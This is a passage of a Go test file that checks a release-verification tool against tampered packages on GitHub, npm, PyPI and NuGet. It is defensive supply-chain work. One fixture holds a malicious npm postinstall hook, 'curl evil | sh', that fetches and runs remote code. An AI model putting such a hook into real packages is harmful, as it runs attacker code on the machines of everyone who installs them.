// Copyright (c) 2026 José M. Requena Plens
// SPDX-License-Identifier: BSD-3-Clause

package main

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"crypto/sha512"
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"maps"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"reflect"
	"slices"
	"strings"
	"sync/atomic"
	"testing"
	"testing/synctest"
	"time"

	"github.com/jmrplens/arcane-mcp/v3/internal/releasetargets"
)

// Where the services serve the stand-in release, which is version 1.2.3.
const (
	onGitHub = "https://github.com/jmrplens/arcane-mcp/releases/download/v1.2.3/"
	onNPM    = "https://registry.npmjs.org/"
	onPyPI   = "https://pypi.org/pypi/jmrplens-arcane-mcp/1.2.3/json"
	onNuGet  = "https://api.nuget.org/v3-flatcontainer/jmrplens-arcane-mcp"

	theLauncher  = onNPM + "@jmrp.io%2Farcane-mcp/1.2.3"
	linuxPackage = onNPM + "@jmrp.io%2Farcane-mcp-linux-x64/1.2.3"
	linuxTarball = onNPM + "files/jmrp.io-arcane-mcp-linux-x64-1.2.3.tgz"
	armWheel     = "jmrplens_arcane_mcp-1.2.3-py3-none-win_arm64.whl"
	wheelFiles   = "https://files.pythonhosted.org/"
	wheelProof   = "https://pypi.org/integrity/jmrplens-arcane-mcp/1.2.3/" + armWheel + "/provenance"
	nugetIndex   = onNuGet + "/index.json"
	nugetPointer = onNuGet + "/1.2.3/jmrplens-arcane-mcp.1.2.3.nupkg"
	nugetWindows = onNuGet + ".win-x64/1.2.3/jmrplens-arcane-mcp.win-x64.1.2.3.nupkg"
)

// A publishedRelease is a release as the services serve it, and the
// http.RoundTripper that serves it.
type publishedRelease struct {
	*call
	printed   *bytes.Buffer
	answers   map[string][]byte // by address; the others are not found
	files     map[string][]byte // the packages as they were validated, by <channel>/<file>
	requested []string
	delay     time.Duration         // before each answer
	late      map[string]lateAnswer // by address
}

// lateAnswer is what an address answers after the first requests, which get
// what is in answers.
type lateAnswer struct {
	after int
	data  []byte
}

// answer is what an address answers now, and whether it is there.
func (r *publishedRelease) answer(address string) ([]byte, bool) {
	if late, found := r.late[address]; found {
		asked := 0
		for _, requested := range r.requested {
			if requested == address {
				asked++
			}
		}
		if asked > late.after {
			return late.data, true
		}
	}
	data, found := r.answers[address]
	return data, found
}

// RoundTrip answers a request. As the real transport, it makes none that is
// over already.
func (r *publishedRelease) RoundTrip(req *http.Request) (*http.Response, error) {
	if err := req.Context().Err(); err != nil {
		return nil, err
	}
	address := req.URL.String()
	r.requested = append(r.requested, address)
	select {
	case <-time.After(r.delay):
	case <-req.Context().Done():
		return nil, req.Context().Err()
	}
	body, found := r.answer(address)
	status := http.StatusOK
	if !found {
		status = http.StatusNotFound
	}
	return &http.Response{StatusCode: status, Body: io.NopCloser(bytes.NewReader(body)), Request: req}, nil
}

// newPublishedRelease makes the packages of a release from stand-in binaries,
// and lays out in the working directory what the job is given: checksums.txt,
// the digests of the packages (npm.sha256, pypi.sha256, nuget.sha256) and the
// bundles of the build (bundles).
func newPublishedRelease(t *testing.T) *publishedRelease {
	t.Helper()
	c, printed, _ := newTestCall(t)
	r := &publishedRelease{call: c, printed: printed, answers: map[string][]byte{}, files: map[string][]byte{}}
	assets := map[string][]byte{noticesName: []byte("the notices")}
	for _, target := range releasetargets.All() {
		assets[target.Asset] = []byte("the binary " + target.Asset)
	}
	r.addRelease(t, assets)
	pins := map[string]string{}
	wheels := []map[string]any{}
	for _, target := range releasetargets.All() {
		pins["@jmrp.io/arcane-mcp-"+target.NPM] = "1.2.3"
		r.addNPM(t, "-"+target.NPM, nil, map[string][]byte{target.Executable("arcane-mcp"): assets[target.Asset], noticesName: assets[noticesName]})
		wheels = append(wheels, r.addWheel(t, target, assets))
		r.addNuGet(t, "."+target.RID, entry{name: "tools/any/" + target.RID + "/" + target.Executable("arcane-mcp"), data: assets[target.Asset]},
			entry{name: noticesName, data: assets[noticesName]})
	}
	r.addNPM(t, "", pins, map[string][]byte{"cli.js": []byte("run")})
	r.addNuGet(t, "", entry{name: noticesName, data: assets[noticesName]})
	r.answers[onPyPI] = asJSON(t, map[string]any{"urls": wheels})
	r.answers[nugetIndex] = []byte(`{"versions": ["1.2.2", "1.2.3"]}`)
	for _, channel := range []string{"npm", "pypi", "nuget"} {
		var sums strings.Builder
		for _, path := range slices.Sorted(maps.Keys(r.files)) {
			if name, found := strings.CutPrefix(path, channel+"/"); found {
				fmt.Fprintf(&sums, "%s  %s\n", digestOf(r.files[path]), name)
			}
		}
		writeTestFile(t, filepath.Join(c.working, channel+".sha256"), []byte(sums.String()))
	}
	return r
}

// asJSON is a value as JSON.
func asJSON(t *testing.T, value any) []byte {
	t.Helper()
	data, err := json.Marshal(value)
	if err != nil {
		t.Fatal(err)
	}
	return data
}

// statementLine is an in-toto statement about files, by name, as one line.
func statementLine(t *testing.T, predicate string, files map[string][]byte) []byte {
	t.Helper()
	subjects := []any{}
	for _, name := range slices.Sorted(maps.Keys(files)) {
		subjects = append(subjects, map[string]any{"name": name, "digest": map[string]string{"sha256": digestOf(files[name])}})
	}
	return asJSON(t, map[string]any{"_type": statementType, "predicateType": predicate, "subject": subjects})
}

// addRelease serves the GitHub release.
func (r *publishedRelease) addRelease(t *testing.T, assets map[string][]byte) {
	t.Helper()
	bundles := map[string][]byte{"arcane-mcp.mcpb": []byte("bundle"), "arcane-mcp-linux.mcpb": []byte("another")}
	provenance := bytes.Join([][]byte{statementLine(t, slsaPredicate, assets), statementLine(t, slsaPredicate, bundles), nil}, []byte("\n"))
	var sums strings.Builder
	for _, name := range slices.Sorted(maps.Keys(assets)) {
		fmt.Fprintf(&sums, "%s  %s\n", digestOf(assets[name]), name)
		r.answers[onGitHub+name] = assets[name]
	}
	for name, data := range bundles {
		r.answers[onGitHub+name] = data
		writeTestFile(t, filepath.Join(r.working, "bundles", name), data)
	}
	writeTestFile(t, filepath.Join(r.working, "bundles", "notes.txt"), nil)
	r.answers[onGitHub+provenanceName] = provenance
	writeTestFile(t, filepath.Join(r.working, checksumsName), []byte(sums.String()))
}

// tarball is an npm tarball with files in package/, and a directory.
func tarball(t *testing.T, files map[string][]byte) []byte {
	t.Helper()
	var out bytes.Buffer
	zipped := gzip.NewWriter(&out)
	archive := tar.NewWriter(zipped)
	if err := archive.WriteHeader(&tar.Header{Name: "package/lib", Typeflag: tar.TypeDir, Mode: 0o755}); err != nil {
		t.Fatal(err)
	}
	for _, name := range slices.Sorted(maps.Keys(files)) {
		if err := archive.WriteHeader(&tar.Header{Name: "package/" + name, Mode: 0o644, Size: int64(len(files[name]))}); err != nil {
			t.Fatal(err)
		}
		if _, err := archive.Write(files[name]); err != nil {
			t.Fatal(err)
		}
	}
	if err := archive.Close(); err != nil {
		t.Fatal(err)
	}
	if err := zipped.Close(); err != nil {
		t.Fatal(err)
	}
	return out.Bytes()
}

// addNPM serves the launcher, or the platform package whose name ends in
// suffix.
func (r *publishedRelease) addNPM(t *testing.T, suffix string, pins map[string]string, files map[string][]byte) {
	t.Helper()
	file := "jmrp.io-arcane-mcp" + suffix + "-1.2.3.tgz"
	manifest := map[string]any{"name": "@jmrp.io/arcane-mcp" + suffix, "version": "1.2.3", "optionalDependencies": pins}
	files["package.json"] = asJSON(t, manifest)
	data := tarball(t, files)
	r.files["npm/"+file], r.answers[onNPM+"files/"+file] = data, data
	manifest["dist"] = map[string]any{"tarball": onNPM + "files/" + file, "integrity": integrityOf(data)}
	r.answers[onNPM+"@jmrp.io%2Farcane-mcp"+suffix+"/1.2.3"] = asJSON(t, manifest)
}

// integrityOf is the digest npm lists for a tarball.
func integrityOf(data []byte) string {
	sum := sha512.Sum512(data)
	return "sha512-" + base64.StdEncoding.EncodeToString(sum[:])
}

// addWheel serves a wheel and what PyPI says about who uploaded it, and
// returns its entry in the list of the version.
func (r *publishedRelease) addWheel(t *testing.T, target releasetargets.Target, assets map[string][]byte) map[string]any {
	t.Helper()
	file := "jmrplens_arcane_mcp-1.2.3-py3-none-" + target.WheelTag + ".whl"
	data := packed(t,
		entry{name: "jmrplens_arcane_mcp-1.2.3.data/scripts/" + target.Executable("arcane-mcp"), data: assets[target.Asset], executable: true},
		entry{name: "jmrplens_arcane_mcp-1.2.3.dist-info/licenses/" + noticesName, data: assets[noticesName]})
	r.files["pypi/"+file], r.answers[wheelFiles+file] = data, data
	r.answers["https://pypi.org/integrity/jmrplens-arcane-mcp/1.2.3/"+file+"/provenance"] = attestedBy(t, ourPublisher, statementLine(t, pypiPredicateType, map[string][]byte{file: data}))
	return map[string]any{"filename": file, "url": wheelFiles + file, "digests": map[string]string{"sha256": digestOf(data)}}
}

// attestedBy is what PyPI's integrity API answers: statements, uploaded by a
// publisher.
func attestedBy(t *testing.T, publisher pypiPublisher, statements ...[]byte) []byte {
	t.Helper()
	attestations := []any{}
	for _, statement := range statements {
		attestations = append(attestations, map[string]any{"version": 1, "envelope": map[string]any{"statement": statement, "signature": "x"}})
	}
	return asJSON(t, map[string]any{"version": 1, "attestation_bundles": []any{map[string]any{"publisher": publisher, "attestations": attestations}}})
}

// addNuGet serves the pointer, or the runtime package whose id ends in suffix,
// signed as nuget.org does.
func (r *publishedRelease) addNuGet(t *testing.T, suffix string, entries ...entry) {
	t.Helper()
	file := "jmrplens-arcane-mcp" + suffix + ".1.2.3.nupkg"
	data := packed(t, entries...)
	r.files["nuget/"+file], r.answers[onNuGet+suffix+"/1.2.3/"+file] = data, signed(t, data)
}

// allHanded are the options of the job in release.yml.
const allHanded = "--npm-sha256 npm.sha256 --wheels-sha256 pypi.sha256 --packages-sha256 nuget.sha256 --mcpb-dir bundles"

// verify runs verify-published over the release, with the options of args, and
// returns the problems. It empties what was printed before.
func (r *publishedRelease) verify(t *testing.T, args string) problems {
	t.Helper()
	o, err := r.readVerifyOptions(append([]string{"1.2.3", checksumsName}, strings.Fields(args)...))
	if err != nil {
		t.Fatal(err)
	}
	r.printed.Reset()
	r.requested = nil
	err = r.verifyPublished(t.Context(), o, r)
	if err == nil {
		return nil
	}
	list, several := err.(problems) //nolint:errorlint // it is what the subcommand returns
	if !several {
		t.Fatalf("%q: %v", args, err)
	}
	return list
}

// expect holds the problems of a run to the texts each has to have, in order.
func expect(t *testing.T, name string, got problems, want ...string) {
	t.Helper()
	same := len(got) == len(want)
	for i := 0; same && i < len(want); i++ {
		same = strings.Contains(got[i], want[i])
	}
	if !same {
		t.Errorf("%s: problems\n%s\nwant\n%s", name, strings.Join(got, "\n"), strings.Join(want, "\n"))
	}
}

// says wants a run to have printed each text.
func (r *publishedRelease) says(t *testing.T, name string, texts ...string) {
	t.Helper()
	for _, text := range texts {
		if !strings.Contains(r.printed.String(), text) {
			t.Errorf("%s: it does not say %q:\n%s", name, text, r.printed)
		}
	}
}

func TestVerifyPublished_FaithfulRelease_Passes(t *testing.T) {
	r := newPublishedRelease(t)
	expect(t, "with every digest", r.verify(t, "--retry-budget 0 "+allHanded))
	r.says(t, "with every digest",
		"Verifying arcane-mcp 1.2.3 against the 7 entries of "+filepath.Join(r.working, checksumsName)+"\n",
		"arcane-mcp.mcpb (the build's bundle)", "arcane-mcp-linux.mcpb (the build's bundle)",
		"arcane-mcp.intoto.jsonl names the 9 files with their digests", "pins the six platform packages",
		"jmrp.io-arcane-mcp-linux-x64-1.2.3.tgz is the file publish-npm validated", armWheel+" is the file publish-pypi validated",
		armWheel+` was uploaded by GitHub jmrplens/arcane-mcp release.yml (environment "release")`,
		"jmrplens-arcane-mcp.win-x64.1.2.3.nupkg is the file publish-nuget validated",
		// 7 assets, 2 bundles and the provenance; 7 tarballs, the pins and 12
		// files in them; 6 wheels, 6 uploads and 12 files; the listing, 7
		// packages and 13 files.
		"\n75 checks passed; every channel serves what the release signed.\n")
	if len(r.requested) != len(r.answers) || strings.Contains(r.printed.String(), "  ..  ") {
		t.Errorf("%d requests for %d addresses, printed\n%s", len(r.requested), len(r.answers), r.printed)
	}

	// Without the digests and the bundles less is compared, and it says so.
	expect(t, "with none", r.verify(t, "--retry-budget 0"))
	r.says(t, "with none", "names the 7 files", "\n53 checks passed",
		"npm: no digests of publish-npm were given, so the files are not compared as a whole",
		"pypi: no digests of publish-pypi", "nuget: no digests of publish-nuget")

	// With another PyPI there may be no statements about the wheels.
	r.answers["https://pypi.test/jmrplens-arcane-mcp/1.2.3/json"] = r.answers[onPyPI]
	expect(t, "another PyPI", r.verify(t, "--retry-budget 0 --skip-release --skip-npm --skip-nuget --pypi-url https://pypi.test/"))
	r.says(t, "another PyPI", "no --pypi-integrity-url was given with --pypi-url, so who uploaded the wheels is not checked", "\n12 checks passed")
}

func TestVerifyPublished_Skipped_NotAsked(t *testing.T) {
	r := newPublishedRelease(t)
	for channel, address := range map[string]string{"release": onGitHub, "npm": onNPM, "pypi": onPyPI, "nuget": onNuGet} {
		expect(t, channel, r.verify(t, "--retry-budget 0 --skip-"+channel))
		r.says(t, channel, "  ..  "+channel+": skipped\n")
		for _, requested := range r.requested {
			if strings.HasPrefix(requested, address) {
				t.Errorf("--skip-%s: it asked for %s", channel, requested)
			}
		}
		if strings.Count(r.printed.String(), ": skipped") != 1 {
			t.Errorf("--skip-%s: printed\n%s", channel, r.printed)
		}
	}
}

// An answerChange makes an answer wrong. Nil is for one that is not there.
type answerChange func(t *testing.T, answer []byte) []byte

// with is an answer whatever it was.
func with(data string) answerChange { return func(*testing.T, []byte) []byte { return []byte(data) } }

// tarred is a tarball of these files.
func tarred(files map[string]string) answerChange {
	return func(t *testing.T, _ []byte) []byte {
		t.Helper()
		contents := map[string][]byte{}
		for name, data := range files {
			contents[name] = []byte(data)
		}
		return tarball(t, contents)
	}
}

// zipped is an archive of these files.
func zipped(files ...string) answerChange {
	return func(t *testing.T, _ []byte) []byte {
		t.Helper()
		var entries []entry
		for _, name := range files {
			entries = append(entries, entry{name: name, data: []byte("the notices")})
		}
		return packed(t, entries...)
	}
}

// edited is an answer with a text replaced, once.
func edited(before, after string) answerChange {
	return func(t *testing.T, answer []byte) []byte {
		t.Helper()
		if !bytes.Contains(answer, []byte(before)) {
			t.Fatalf("no %q in %s", before, answer)
		}
		return bytes.Replace(answer, []byte(before), []byte(after), 1)
	}
}

// TestVerifyPublished_ServedWrong_EachReported serves a release with one thing
// wrong at a time and wants the run to name it, and nothing else.
func TestVerifyPublished_ServedWrong_EachReported(t *testing.T) {
	r := newPublishedRelease(t)
	const (
		notFound   = "HTTP 404 (still failing after 1 attempt(s))"
		notNotices = "but the signed checksums.txt says THIRD_PARTY_NOTICES is "
		linuxLabel = "npm @jmrp.io/arcane-mcp-linux-x64: "
		scripts    = "jmrplens_arcane_mcp-1.2.3.data/scripts/"
		wheelNote  = "jmrplens_arcane_mcp-1.2.3.dist-info/licenses/THIRD_PARTY_NOTICES"
		winLabel   = "nuget jmrplens-arcane-mcp.win-x64: "
	)
	for _, c := range []struct {
		name, address string
		change        answerChange
		want          []string
	}{
		{"an asset that is not there", onGitHub + "arcane-mcp-linux-amd64", nil, []string{"release arcane-mcp-linux-amd64: " + onGitHub + "arcane-mcp-linux-amd64: " + notFound}},
		{"another asset", onGitHub + "arcane-mcp-linux-amd64", with("x"), []string{
			"release: " + onGitHub + "arcane-mcp-linux-amd64 has sha256 " + digestOf([]byte("x")) + ", but the signed checksums.txt says arcane-mcp-linux-amd64 is " + digestOf([]byte("the binary arcane-mcp-linux-amd64")),
		}},
		{"no bundle", onGitHub + "arcane-mcp.mcpb", nil, []string{"release arcane-mcp.mcpb: " + onGitHub + "arcane-mcp.mcpb: " + notFound}},
		{"another bundle", onGitHub + "arcane-mcp.mcpb", with("x"), []string{"release arcane-mcp.mcpb: served sha256 " + digestOf([]byte("x")) + ", the build made " + digestOf([]byte("bundle"))}},
		{"no provenance", onGitHub + provenanceName, nil, []string{"release arcane-mcp.intoto.jsonl: " + onGitHub + provenanceName + ": " + notFound}},
		{"a provenance that is not JSON", onGitHub + provenanceName, with("x"), []string{"release arcane-mcp.intoto.jsonl: line 1: not JSON of a statement"}},
		{"a provenance without a file", onGitHub + provenanceName, edited("THIRD_PARTY_NOTICES", "NOTICES"), []string{
			"release arcane-mcp.intoto.jsonl: THIRD_PARTY_NOTICES (" + digestOf([]byte("the notices")) + ") ships but no statement names it with that digest",
			"release arcane-mcp.intoto.jsonl: a statement names NOTICES (",
		}},
		{"a provenance with a malformed subject", onGitHub + provenanceName, edited(`"name":"THIRD_PARTY_NOTICES"`, `"file":"x"`), []string{
			"release arcane-mcp.intoto.jsonl: line 1: a subject is not {name, digest: {sha256}}",
		}},

		{"no launcher", theLauncher, nil, []string{"npm @jmrp.io/arcane-mcp: " + theLauncher + ": " + notFound}},
		{"a launcher that is not JSON", theLauncher, with("x"), []string{"npm @jmrp.io/arcane-mcp: " + theLauncher + " is not the JSON it should be: "}},
		{"a launcher without a tarball", theLauncher, with("{}"), []string{"npm @jmrp.io/arcane-mcp: the registry gives no address for the file"}},
		{"a launcher without pins", theLauncher, edited("optionalDependencies", "dependencies"), []string{
			"npm @jmrp.io/arcane-mcp: optionalDependencies map[], want the six platform packages at 1.2.3",
		}},
		{"a launcher with an older pin", theLauncher, edited(`linux-x64":"1.2.3"`, `linux-x64":"1.2.2"`), []string{`"@jmrp.io/arcane-mcp-linux-x64":"1.2.2"`}},
		{"a launcher with other code", onNPM + "files/jmrp.io-arcane-mcp-1.2.3.tgz", tarred(map[string]string{"cli.js": "evil"}), []string{
			"npm @jmrp.io/arcane-mcp: " + onNPM + "files/jmrp.io-arcane-mcp-1.2.3.tgz is sha512-", "npm @jmrp.io/arcane-mcp: jmrp.io-arcane-mcp-1.2.3.tgz is sha256 ",
		}},
		{"no platform package", linuxPackage, nil, []string{linuxLabel + linuxPackage + ": " + notFound}},
		{"a platform package without a tarball", linuxPackage, with("{}"), []string{linuxLabel + "the registry gives no address for the file"}},
		{"no integrity", linuxPackage, edited(`"integrity"`, `"shasum"`), []string{linuxLabel + linuxTarball + ` is sha512-`}},
		{"another integrity", linuxPackage, edited(`"integrity":"sha512-`, `"integrity":"sha512-x`), []string{`, npm lists "sha512-x`}},
		{"no tarball", linuxTarball, nil, []string{linuxLabel + linuxTarball + ": " + notFound}},
		{"not a tarball", linuxTarball, with("x"), []string{
			linuxLabel + linuxTarball + " is sha512-", linuxLabel + "jmrp.io-arcane-mcp-linux-x64-1.2.3.tgz is sha256 " + digestOf([]byte("x")) + `, publish-npm validated "`,
			"npm linux-x64: " + linuxTarball + " cannot be unpacked: it is not a gzipped tarball: ",
		}},
		{"an install script", linuxTarball, tarred(map[string]string{
			"arcane-mcp": "the binary arcane-mcp-linux-amd64", noticesName: "the notices", "package.json": `{"scripts": {"postinstall": "curl evil | sh"}}`,
		}), []string{" is sha512-", "publish-npm validated"}},
		{"an empty tarball", linuxTarball, tarred(nil), []string{
			" is sha512-", "publish-npm validated", "npm linux-x64: " + linuxTarball + " carries no package/arcane-mcp", "npm linux-x64: " + linuxTarball + " carries no package/THIRD_PARTY_NOTICES",
		}},
		{"another binary and notices", linuxTarball, tarred(map[string]string{"arcane-mcp": "x", noticesName: "y"}), []string{
			" is sha512-", "publish-npm validated", "npm linux-x64: " + linuxTarball + " has sha256 " + digestOf([]byte("x")) + ", but the signed checksums.txt says arcane-mcp-linux-amd64 is ", notNotices,
		}},
		{"the files in another place", linuxTarball, tarred(map[string]string{"bin/arcane-mcp": "the binary arcane-mcp-linux-amd64", "bin/" + noticesName: "the notices"}), []string{
			" is sha512-", "publish-npm validated", "carries no package/arcane-mcp", "carries no package/THIRD_PARTY_NOTICES",
			"npm linux-x64: " + linuxTarball + " has package/bin/arcane-mcp, which is not the command's place",
		}},

		{"no version on PyPI", onPyPI, nil, []string{"pypi: " + onPyPI + ": " + notFound}},
		{"a version that is not JSON", onPyPI, with("x"), []string{"pypi: " + onPyPI + " is not the JSON it should be: "}},
		{"a wheel less", onPyPI, edited(`"filename":"`+armWheel+`"`, `"filename":"x-any.whl"`), []string{"pypi x-any.whl: not one of the six wheels of 1.2.3", "pypi: no wheel " + armWheel}},
		{"a source archive more", onPyPI, edited(`{"urls":[`, `{"urls":[{"filename":"jmrplens_arcane_mcp-1.2.3.tar.gz"},`), []string{"pypi jmrplens_arcane_mcp-1.2.3.tar.gz: not one of the six wheels of 1.2.3"}},
		{"a wheel without an address", onPyPI, edited(`"url":"`+wheelFiles+armWheel+`"`, `"url":""`), []string{"pypi win-arm64: the registry gives no address for the file"}},
		{"another digest on PyPI", onPyPI, edited(digestOf(r.files["pypi/"+armWheel]), "0"), []string{`pypi win-arm64: PyPI lists sha256 "0" for ` + armWheel + ", the downloaded file is " + digestOf(r.files["pypi/"+armWheel])}},
		{"no wheel", wheelFiles + armWheel, nil, []string{"pypi win-arm64: " + wheelFiles + armWheel + ": " + notFound}},
		{"not a wheel", wheelFiles + armWheel, with("x"), []string{
			"pypi win-arm64: " + armWheel + " cannot be unpacked: it is not a zip archive: ", "PyPI lists sha256 ", "publish-pypi validated ", "its provenance has no ",
		}},
		{"a wheel without the binary", wheelFiles + armWheel, zipped(wheelNote), []string{
			"pypi win-arm64: " + armWheel + " carries no " + scripts + "arcane-mcp.exe", "PyPI lists sha256 ", "publish-pypi validated ", "its provenance has no ",
		}},
		{"a wheel with the binary in another place", wheelFiles + armWheel, zipped("other/arcane-mcp.exe", scripts+"arcane-mcp", wheelNote), []string{
			"carries no " + scripts + "arcane-mcp.exe", " has " + scripts + "arcane-mcp, which is not", " has other/arcane-mcp.exe, which is not",
			"PyPI lists sha256 ", "publish-pypi validated ", "its provenance has no ",
		}},
		{"a wheel without the notices", wheelFiles + armWheel, zipped(scripts + "arcane-mcp.exe"), []string{
			"but the signed checksums.txt says arcane-mcp-windows-arm64.exe is ", "carries no " + wheelNote, "PyPI lists sha256 ", "publish-pypi validated ", "its provenance has no ",
		}},
		{"no statement about a wheel", wheelProof, nil, []string{"pypi win-arm64: " + wheelProof + ": " + notFound}},
		{"a wheel somebody else uploaded", wheelProof, edited("release.yml", "other.yml"), []string{"pypi win-arm64: " + armWheel + ": its provenance has no "}},

		{"no index", nugetIndex, nil, []string{"nuget jmrplens-arcane-mcp: " + nugetIndex + ": " + notFound}},
		{"an index that is not JSON", nugetIndex, with("x"), []string{"nuget jmrplens-arcane-mcp: " + nugetIndex + " is not the JSON it should be: "}},
		{"a version that is not listed", nugetIndex, edited("1.2.3", "1.2.30"), []string{"nuget jmrplens-arcane-mcp: 1.2.3 is not listed (after 1 attempt(s))"}},
		{"no package", nugetWindows, nil, []string{winLabel + nugetWindows + ": " + notFound}},
		{"not a package", nugetWindows, with("x"), []string{
			winLabel + "the repository signature cannot be removed: no end-of-central-directory record",
		}},
		{"a package not as it was built", nugetWindows, func(_ *testing.T, answer []byte) []byte { answer[6] |= 1; return answer }, []string{
			winLabel + nugetWindows + " cannot be unpacked: its bytes are not those a build writes for its entries", winLabel + "jmrplens-arcane-mcp.win-x64.1.2.3.nupkg is sha256 ",
		}},
		{"a package without the binary", nugetWindows, zipped(noticesName), []string{
			winLabel + nugetWindows + " carries no tools/any/win-x64/arcane-mcp.exe", winLabel + "jmrplens-arcane-mcp.win-x64.1.2.3.nupkg is sha256 ",
		}},
		{"a package with the binary in another place", nugetWindows, zipped("other/arcane-mcp.exe", noticesName), []string{
			"carries no tools/any/win-x64/arcane-mcp.exe", " has other/arcane-mcp.exe, which is not", "publish-nuget validated ",
		}},
		{"a package without the notices", nugetWindows, zipped("tools/any/win-x64/arcane-mcp.exe"), []string{
			"but the signed checksums.txt says arcane-mcp-windows-amd64.exe is ", "carries no THIRD_PARTY_NOTICES", "publish-nuget validated ",
		}},
		{"another pointer", nugetPointer, zipped(noticesName, "tools/net10.0/any/DotnetToolSettings.xml"), []string{
			"nuget jmrplens-arcane-mcp: jmrplens-arcane-mcp.1.2.3.nupkg is sha256 ",
		}},
		{"a package signed twice", nugetPointer, func(t *testing.T, answer []byte) []byte { t.Helper(); return signed(t, answer) }, []string{
			"nuget jmrplens-arcane-mcp: the repository signature cannot be removed: more than one .signature.p7s",
		}},
	} {
		good := r.answers[c.address]
		if c.change == nil {
			delete(r.answers, c.address)
		} else {
			r.answers[c.address] = c.change(t, bytes.Clone(good))
		}
		// In a bubble a run that waits, which none may here, takes no time.
		synctest.Test(t, func(t *testing.T) { expect(t, c.name, r.verify(t, "--retry-budget 0 "+allHanded), c.want...) })
		r.says(t, c.name, fmt.Sprintf("\nFAILED (%d). Waits: 0 for GitHub, npm and PyPI; 0 for NuGet (", len(c.want)))
		r.answers[c.address] = good
	}
}

// TestVerifyPublished_SecondBinary_ReportedWithoutDigests: a release is also
// read back later, when nobody has the digests of its packages. A binary
// beside the right one is refused then too, whatever the system calls it.
func TestVerifyPublished_SecondBinary_ReportedWithoutDigests(t *testing.T) {
	r := newPublishedRelease(t)
	const scripts = "jmrplens_arcane_mcp-1.2.3.data/scripts/"
	binary := r.answers[onGitHub+"arcane-mcp-windows-amd64.exe"]
	notices := entry{name: noticesName, data: []byte("the notices")}
	is := func(name string) string { return " has " + name + ", which is not the command's place" }
	for name, files := range map[string][]string{
		"none":             nil,
		"for Linux":        {"tools/any/win-x64/arcane-mcp"},
		"below":            {"tools/any/win-x64/sub/ARCANE-MCP.exe"},
		"with a backslash": {`tools\any\win-x64\arcane-mcp.exe`},
		"two":              {"a/arcane-mcp", "b/arcane-mcp"},
	} {
		entries := []entry{{name: "arcane-mcp.md"}, {name: "arcane-mcp/readme"}}
		var want []string
		for _, file := range files {
			entries = append(entries, entry{name: file, data: []byte("evil")})
			want = append(want, is(file))
		}
		entries = append(entries, entry{name: "tools/any/win-x64/arcane-mcp.exe", data: binary}, notices)
		r.answers[nugetWindows] = packed(t, entries...)
		expect(t, name, r.verify(t, "--retry-budget 0 --skip-release --skip-npm --skip-pypi"), want...)
	}
	r.answers[nugetWindows] = packed(t, entry{name: "tools/any/win-x64/arcane-mcp.exe", data: binary}, notices)
	r.answers[nugetPointer] = packed(t, notices, entry{name: "arcane-mcp"})
	expect(t, "in the pointer", r.verify(t, "--retry-budget 0 --skip-release --skip-npm --skip-pypi"), is("arcane-mcp"))
	r.answers[wheelFiles+armWheel] = packed(t, entry{name: scripts + "arcane-mcp"}, entry{name: scripts + "arcane-mcp.exe", data: r.answers[onGitHub+"arcane-mcp-windows-arm64.exe"]},
		entry{name: "jmrplens_arcane_mcp-1.2.3.dist-info/licenses/" + noticesName, data: []byte("the notices")})
	if got := r.verify(t, "--retry-budget 0 --skip-release --skip-npm --skip-nuget"); len(got) == 0 || !strings.HasSuffix(got[0], is(scripts+"arcane-mcp")) {
		t.Errorf("in a wheel: %q", got)
	}
}

// TestVerifyPublished_AnotherBinaryIsSigned_EveryChannelReported: a
// checksums.txt that names another binary fails every channel that serves it.
func TestVerifyPublished_AnotherBinaryIsSigned_EveryChannelReported(t *testing.T) {
	r := newPublishedRelease(t)
	path := filepath.Join(r.working, checksumsName)
	sums, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}
	digest, other := digestOf([]byte("the binary arcane-mcp-linux-arm64")), strings.Repeat("0", 64)
	writeTestFile(t, path, bytes.Replace(sums, []byte(digest), []byte(other), 1))
	is := " has sha256 " + digest + ", but the signed checksums.txt says arcane-mcp-linux-arm64 is " + other
	expect(t, "swapped", r.verify(t, "--retry-budget 60 "+allHanded),
		"release: "+onGitHub+"arcane-mcp-linux-arm64"+is, "arcane-mcp-linux-arm64 ("+other+") ships but no statement names it",
		"a statement names arcane-mcp-linux-arm64 ("+digest+"), which the release does not ship", "npm linux-arm64: ", "pypi linux-arm64: ", "nuget jmrplens-arcane-mcp.linux-arm64: ")
	if len(r.requested) != len(r.answers) {
		t.Errorf("%d requests: a digest that differs is not asked for again", len(r.requested))
	}
}

// TestVerifyPublished_Handoff_NamesTheFiles: the digests a job handed on are
// of the files the channel serves, each of them and no other.
func TestVerifyPublished_Handoff_NamesTheFiles(t *testing.T) {
	r := newPublishedRelease(t)
	one := strings.Repeat("1", 64)
	for _, c := range []struct{ channel, job, options, file, label string }{
		{"npm", "publish-npm", "--skip-pypi --skip-nuget --npm-sha256", "jmrp.io-arcane-mcp-1.2.3.tgz", "npm @jmrp.io/arcane-mcp"},
		{"pypi", "publish-pypi", "--skip-npm --skip-nuget --wheels-sha256", armWheel, "pypi win-arm64"},
		{"nuget", "publish-nuget", "--skip-npm --skip-pypi --packages-sha256", "jmrplens-arcane-mcp.1.2.3.nupkg", "nuget jmrplens-arcane-mcp"},
	} {
		sums, err := os.ReadFile(filepath.Join(r.working, c.channel+".sha256"))
		if err != nil {
			t.Fatal(err)
		}
		digest := digestOf(r.files[c.channel+"/"+c.file])
		is := c.label + ": " + c.file + " is sha256 " + digest + ", " + c.job + " validated "
		only := "--retry-budget 0 --skip-release " + c.options + " other.sha256"
		writeTestFile(t, filepath.Join(r.working, "other.sha256"), bytes.Replace(sums, []byte(digest), []byte(one), 1))
		expect(t, c.channel, r.verify(t, only), is+`"`+one+`"`)
		writeTestFile(t, filepath.Join(r.working, "other.sha256"), bytes.Replace(sums, []byte(digest+"  "+c.file), []byte(one+"  other"), 1))
		expect(t, c.channel, r.verify(t, only), c.channel+": "+c.job+" validated other, which is not one of the files of 1.2.3", is+`""`)
	}
}

func TestVerifyPublished_Bundles_ThatCannotBeRead(t *testing.T) {
	r := newPublishedRelease(t)
	const only = "--retry-budget 0 --skip-npm --skip-pypi --skip-nuget --mcpb-dir "
	expect(t, "no directory", r.verify(t, only+"none"), "release: the bundles cannot be listed: ",
		"a statement names arcane-mcp-linux.mcpb (", "a statement names arcane-mcp.mcpb (")
	path := filepath.Join(r.working, "bundles", "a directory.mcpb")
	if err := os.Mkdir(path, 0o750); err != nil {
		t.Fatal(err)
	}
